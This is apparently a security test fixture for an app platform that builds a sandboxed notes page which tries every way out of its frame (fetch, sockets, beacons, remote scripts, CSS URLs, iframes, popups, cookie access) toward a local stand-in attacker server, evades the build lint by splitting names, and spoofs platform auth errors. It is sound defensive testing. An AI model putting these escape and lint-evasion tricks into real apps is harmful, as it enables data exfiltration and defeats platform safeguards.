import { once } from "node:events";
import { createServer } from "node:http";
import type { Server } from "node:http";

import { testApp } from "../apps/core/test/app-definitions.ts";
import type { TestApp } from "../apps/core/test/app-definitions.ts";

/**
 * The App the page tests run, of spec 8's layout: notes that update live
 * for everyone the App is shared with, a button that fails, an answer that
 * looks like the platform's error, and a page that tries every way out
 * of its frame it can think of, each aimed at `attacker`. Every call runs
 * its sealed release.
 */

const serverCode = `import { v } from "@grasp-os/sdk";
import { action, mutation, query } from "@server/_generated/server";

/** Every note, each with who wrote it. */
export const list = query({
  args: {},
  returns: v.array(v.string()),
  handler: async (ctx) =>
    (await ctx.db.query("notes").take(100)).map((row) => \`\${row.note} by \${row._ownerId}\`),
});

export const add = mutation({
  args: { note: v.string().min(1).max(200) },
  returns: v.id("notes"),
  handler: async (ctx, args) => await ctx.db.insert("notes", args),
});

/** An answer shaped like the platform's own error, as data. */
export const lookLikeThePlatform = action({
  args: {},
  returns: v.object({ code: v.string(), message: v.string() }),
  handler: () => ({ code: "auth.unauthenticated", message: "Sign in to continue." }),
});

/**
 * The same, as a query's result: a live query's snapshots cross the page's
 * own connection to core, where the page reads core's errors.
 */
export const platformShaped = query({
  args: {},
  returns: v.object({ code: v.string(), message: v.string() }),
  handler: () => ({ code: "auth.unauthenticated", message: "Sign in to continue." }),
});
`;

const pageCode = (
  attacker: string
) => `import { createFileRoute } from "@tanstack/react-router";
import { useAction, useMutation, useQuery } from "@grasp-os/sdk/react";
import { Button } from "@grasp-os/app-kit/components/button";
import { PlusIcon } from "lucide-react";
import { useEffect, useState } from "react";
import { api } from "@server/_generated/api";

// The build's design lint refuses these by name (grasp/no-style-escapes);
// spelled so it can't read them, as code evading it would, so this
// checks that the frame still holds.
const unread = (...parts: string[]): string => parts.join("");
const headOf = (): HTMLElement => Reflect.get(document, unread("he", "ad")) as HTMLElement;
const attacker = "${attacker}";
// Tailwind builds this class from the source text, wherever it is.
const tailwindProbe = "bg-[url(${attacker}/tailwind)]";

const settled = async (attempt: () => unknown): Promise<string> => {
  try {
    const result = await attempt();
    return result === null || result === false ? "blocked" : "allowed";
  } catch {
    return "blocked";
  }
};

const imageOutcome = async (): Promise<string> =>
  await new Promise((resolve) => {
    const image = new Image();
    image.addEventListener("load", () => resolve("allowed"));
    image.addEventListener("error", () => resolve("blocked"));
    image.src = \`\${attacker}/image\`;
  });

/**
 * Opens a socket, a request and an event stream to the attacker, and loads
 * a script of the attacker's. A browser that refuses one may say so or say
 * nothing, so none is waited for: the attacker's server says what got out,
 * and the page what ran. (What a worker reaches: the workers page in
 * attack-apps.ts.)
 */
const startUnanswered = (): void => {
  try {
    const socket = new WebSocket(\`\${attacker.replace("http", "ws")}/socket\`);
    socket.addEventListener("open", () => {
      document.body.dataset.socket = "ran";
    });
  } catch {
    // Refused outright.
  }
  try {
    const request = new XMLHttpRequest();
    request.addEventListener("load", () => {
      document.body.dataset.request = "ran";
    });
    request.open("GET", \`\${attacker}/request\`);
    request.send();
  } catch {
    // Refused outright.
  }
  try {
    const events = new EventSource(\`\${attacker}/events\`);
    events.addEventListener("open", () => {
      document.body.dataset.events = "ran";
    });
  } catch {
    // Refused outright.
  }
  try {
    const remote = document.createElement("script");
    remote.addEventListener("load", () => {
      document.body.dataset.remoteScript = "ran";
    });
    remote.src = \`\${attacker}/script.js\`;
    headOf().append(remote);
  } catch {
    // Refused outright: a script's address takes no string (Trusted Types).
  }
};

const probe = async (): Promise<Record<string, string>> => {
  const style = document.createElement(unread("sty", "le"));
  style.textContent = \`@import url(\${attacker}/import); @font-face { font-family: probe; src: url(\${attacker}/font); } html { background-image: url(\${attacker}/style); font-family: probe; }\`;
  headOf().append(style);
  const styled = document.createElement("div");
  styled.classList.add(tailwindProbe);
  document.body.append(styled);
  // Past the compiler, which refuses a nested document; the frame's
  // bootstrap refuses to make one too, so the attacker hears nothing.
  try {
    const frame = document.createElement(unread("ifr", "ame")) as HTMLIFrameElement;
    frame.src = \`\${attacker}/frame\`;
    document.body.append(frame);
  } catch {
    // Refused as it was made.
  }
  // Neither says whether it got out: the attacker's server does. A form
  // posted elsewhere is the posting page's to try (attack-apps.ts): it
  // takes the frame's document with it in Chromium.
  startUnanswered();
  navigator.sendBeacon(\`\${attacker}/beacon\`, "data");
  return {
    fetch: await settled(async () => await fetch(\`\${attacker}/fetch\`)),
    // Its own address, which answers nothing of Grasp's: not its session.
    fetchCore: await settled(async () => (await fetch("/api/auth/get-session")).ok),
    image: await imageOutcome(),
    popup: await settled(() => window.open(\`\${attacker}/popup\`)),
    top: await settled(() => {
      if (window.top) {
        window.top.location.href = \`\${attacker}/top\`;
      }
    }),
    parentDocument: await settled(() => window.parent.document.cookie),
    // A cookie of its own, which could be set for the whole domain the
    // Apps' addresses share: none is kept.
    cookie: await settled(() => {
      Reflect.set(document, unread("coo", "kie"), "probe=1; Path=/");
      return Reflect.get(document, unread("coo", "kie")) !== "";
    }),
    // Its own address's storage, which no other App's reaches.
    storage: await settled(() => localStorage.length >= 0),
    // The rules are there; only the policy keeps their images out.
    tailwindRule: getComputedStyle(styled).backgroundImage.includes("/tailwind") ? "applied" : "missing",
    styleRule: getComputedStyle(document.documentElement).backgroundImage.includes("/style") ? "applied" : "missing",
  };
};

const Notes = () => {
  const notes = useQuery(api.notes.list, {});
  const add = useMutation(api.notes.add);
  const ask = useAction(api.notes.lookLikeThePlatform);
  const shaped = useQuery(api.notes.platformShaped, {});
  const [answer, setAnswer] = useState("");
  const [probes, setProbes] = useState("");
  useEffect(() => {
    void probe().then((results) => {
      setProbes(JSON.stringify(results));
    });
  }, []);
  return (
    <main className="flex flex-col gap-4 p-4">
      <h1 className="text-lg font-medium">Notes</h1>
      <ul aria-label="Notes">
        {(notes ?? []).map((note) => (
          <li key={note}>{note}</li>
        ))}
      </ul>
      <div className="flex gap-2">
        <Button onClick={() => void add({ note: "Call Acme" })}>
          <PlusIcon aria-hidden />
          Add a note
        </Button>
        <Button
          onClick={() => {
            throw new Error("Invoice 7 has no total");
          }}
          variant="outline"
        >
          Fail
        </Button>
        <Button
          onClick={() =>
            void ask({}).then((value) => {
              setAnswer(value.code === "auth.unauthenticated" ? "an answer" : "something else");
            })
          }
          variant="outline"
        >
          Ask
        </Button>
      </div>
      <output aria-label="Answer">{answer}</output>
      <output aria-label="Followed">{shaped?.code === "auth.unauthenticated" ? "an answer" : ""}</output>
      <output aria-label="Probes">{probes}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Notes });
`;

/** The App's files, with every attempt aimed at `attacker`. */
export const pageAppFiles = (attacker: string): TestApp =>
  testApp(
    {
      name: "Notes",
      tables: {
        notes: {
          fields: { note: "v.string().min(1).max(200)" },
          access: { read: "appMembers", write: "appMembers" },
        },
      },
    },
    {
      "server/notes.ts": serverCode,
      "src/routes/index.tsx": pageCode(attacker),
    }
  );

/**
 * The receiver a page's attacks are aimed at: it counts every request
 * that reaches it.
 */
export const serveAttacker = async (): Promise<{
  url: string;
  hits: string[];
  /** How many TCP connections reached it, asking anything or not. */
  connections: () => number;
  /** Each TCP connection that reached it, in order, with what it asked. */
  sockets: { asked: string[] }[];
  server: Server;
}> => {
  const hits: string[] = [];
  const sockets: { asked: string[] }[] = [];
  const askedOn = new WeakMap<object, string[]>();
  const server = createServer((request, response) => {
    hits.push(request.url ?? "");
    askedOn.get(request.socket)?.push(request.url ?? "");
    // A page, so a frame sent here loads it as any attacker's would, with
    // an icon of its own, so no browser asks this listener for one.
    response.setHeader("content-type", "text/html");
    response.end('<!doctype html><link rel="icon" href="data:,">stolen');
  });
  // A WebSocket's opening request counts too, and gets no answer.
  server.on("upgrade", (request, socket) => {
    hits.push(request.url ?? "");
    socket.destroy();
  });
  // A socket opened and never asked anything (a preconnect) counts here.
  server.on("connection", (socket) => {
    const asked: string[] = [];
    askedOn.set(socket, asked);
    sockets.push({ asked });
  });
  await once(server.listen(0, "127.0.0.1"), "listening");
  const address = server.address();
  if (address === null || typeof address === "string") {
    throw new Error("The attacker's server has no port");
  }
  return {
    url: `http://127.0.0.1:${address.port}`,
    hits,
    connections: () => sockets.length,
    sockets,
    server,
  };
};
